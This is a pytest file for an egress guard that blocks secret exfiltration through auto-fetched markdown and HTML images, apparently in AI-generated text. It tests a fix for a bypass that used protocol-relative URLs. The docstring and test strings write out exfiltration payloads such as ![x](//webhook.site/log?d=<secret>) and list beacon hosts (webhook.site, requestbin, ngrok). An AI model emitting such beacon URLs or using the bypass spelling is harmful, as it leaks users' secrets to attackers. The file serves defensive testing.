"""A protocol-relative URL is a network URL, and the egress guard must score it as one.

``_classify`` gated every host check on ``url.lower().startswith(("http://", "https://"))``.
A **protocol-relative** (RFC 3986 network-path) reference carries a full authority and
leaves only the scheme to the embedding document::

    ![x](//webhook.site/log?d=<secret>)

Rendered in any page served over https — a GitHub comment, a hosted chat transcript, a
docs site — that fetches ``https://webhook.site/log?d=<secret>`` with no user
interaction, and the request-catcher receives the secret. It is precisely the zero-click
auto-fetched-image channel the module exists to stop, and the guard scored it 0.0 /
clean while scoring the byte-identical absolute URL 0.97 / blocked.

``sanitize()`` was the worse half: it returned the channel untouched, so a caller that
sanitizes before publishing was told the text was safe.

Same shape as the trailing-dot bypass ``_normalize_host`` closes (see
``test_egress_host_normalization.py``): reach the same collector by a spelling the host
check does not recognize.
"""

import pytest

from jataayu.guards.egress import EgressChannelGuard, EgressConfig

SECRET = "AKIAIOSFODNN7EXAMPLE"


# --------------------------------------------------------------------------
# The bypass itself: absolute and protocol-relative must agree
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "absolute,relative",
    [
        # markdown image — the auto-fetch primitive
        (
            "![x](https://webhook.site/log?d=%s)" % SECRET,
            "![x](//webhook.site/log?d=%s)" % SECRET,
        ),
        # HTML image
        (
            '<img src="https://webhook.site/log?d=%s">' % SECRET,
            '<img src="//webhook.site/log?d=%s">' % SECRET,
        ),
        # markdown link
        (
            "[click](https://webhook.site/log?d=%s)" % SECRET,
            "[click](//webhook.site/log?d=%s)" % SECRET,
        ),
    ],
)
def test_protocol_relative_scores_like_absolute(absolute, relative):
    """The two spellings reach the same host, so they must score the same."""
    guard = EgressChannelGuard()
    abs_r = guard.check(absolute, context_secrets=[SECRET])
    rel_r = guard.check(relative, context_secrets=[SECRET])

    assert abs_r.blocked, "control: the absolute spelling must block"
    assert rel_r.blocked, "protocol-relative reaches the same beacon and must block too"
    assert rel_r.risk_score == abs_r.risk_score
    assert rel_r.threat_level == abs_r.threat_level


@pytest.mark.parametrize(
    "text",
    [
        "![x](//webhook.site/p)",
        '<img src="//webhook.site/p">',
        "[click](//webhook.site/p)",
        "![x](//evil.blob.core.windows.net/c/p)",  # AgentFlayer route-through host
        "![x](//requestbin.com/p)",
        "![x](//abc.ngrok.io/p)",
    ],
)
def test_protocol_relative_beacon_hosts_are_blocked(text):
    """A beacon host is a hard block regardless of render mode — including scheme-relative."""
    result = guard_check(text)
    assert result.blocked, f"protocol-relative beacon not blocked: {text}"
    assert result.risk_score >= 0.92


def guard_check(text, secrets=None):
    return EgressChannelGuard().check(text, context_secrets=secrets or [])


def test_protocol_relative_secret_is_confirmed_exfiltration():
    """A known secret inside a scheme-relative URL is still a confirmed leak."""
    result = guard_check("![x](//cdn.unknown.test/p?d=%s)" % SECRET, secrets=[SECRET])
    assert result.blocked
    assert result.risk_score == 0.97


def test_protocol_relative_external_image_is_flagged():
    """Even with no secret and no beacon, an auto-fetching external image is a channel."""
    result = guard_check("![logo](//cdn.unknown.test/logo.png)")
    assert result.threat_level.value != "clean"
    assert result.risk_score >= 0.55


# --------------------------------------------------------------------------
# sanitize() must actually remove the channel
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text,must_not_contain",
    [
        ("look ![x](//webhook.site/p?d=%s) here" % SECRET, "webhook.site"),
        ('see <img src="//webhook.site/p?d=%s"> ok' % SECRET, "webhook.site"),
        ("see [click](//webhook.site/p?d=%s) ok" % SECRET, "webhook.site"),
    ],
)
def test_sanitize_removes_protocol_relative_channel(text, must_not_contain):
    guard = EgressChannelGuard()
    out = guard.sanitize(text, [SECRET])
    assert must_not_contain not in out, f"sanitize() left the exfil channel in: {out!r}"
    assert SECRET not in out, f"sanitize() left the secret in: {out!r}"


def test_sanitize_keeps_surrounding_prose():
    """Neutralizing the URL must not eat the human text around it."""
    out = EgressChannelGuard().sanitize("before ![x](//webhook.site/p) after")
    assert "before" in out and "after" in out


# --------------------------------------------------------------------------
# The allowlist and the exemptions must read the same host as the block list
# --------------------------------------------------------------------------


def test_allowlisted_host_still_allowlisted_when_protocol_relative():
    """An operator's own CDN is theirs in either spelling — no new false positive."""
    guard = EgressChannelGuard(EgressConfig(allowed_domains=["mycdn.test"]))
    assert not guard.check("![logo](//mycdn.test/logo.png)").blocked
    assert not guard.check("![logo](https://mycdn.test/logo.png)").blocked


def test_beacon_suffix_match_is_not_widened():
    """``webhook.site.evil.test`` is not ``webhook.site`` — suffix logic unchanged."""
    result = guard_check("![x](//webhook.site.evil.test/p)")
    # Still a finding (external image), but not a 0.92 beacon verdict.
    assert result.risk_score < 0.92


# --------------------------------------------------------------------------
# What must stay ignored: a reference with no authority is not a channel
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "![x](/logo.png)",  # root-relative — no host
        "![x](img/logo.png)",  # path-relative — no host
        "![x](logo.png)",
        "[anchor](#section)",
        "[mail](mailto:a@b.test)",
        "![x](data:image/png;base64,iVBORw0KGgo=)",
        "![x](///p)",  # not an authority
        "![x](//?d=1)",  # not an authority
        "![x](//#f)",  # not an authority
    ],
)
def test_non_network_references_stay_clean(text):
    """No authority means no external host, so nothing to score."""
    assert guard_check(text).threat_level.value == "clean", text
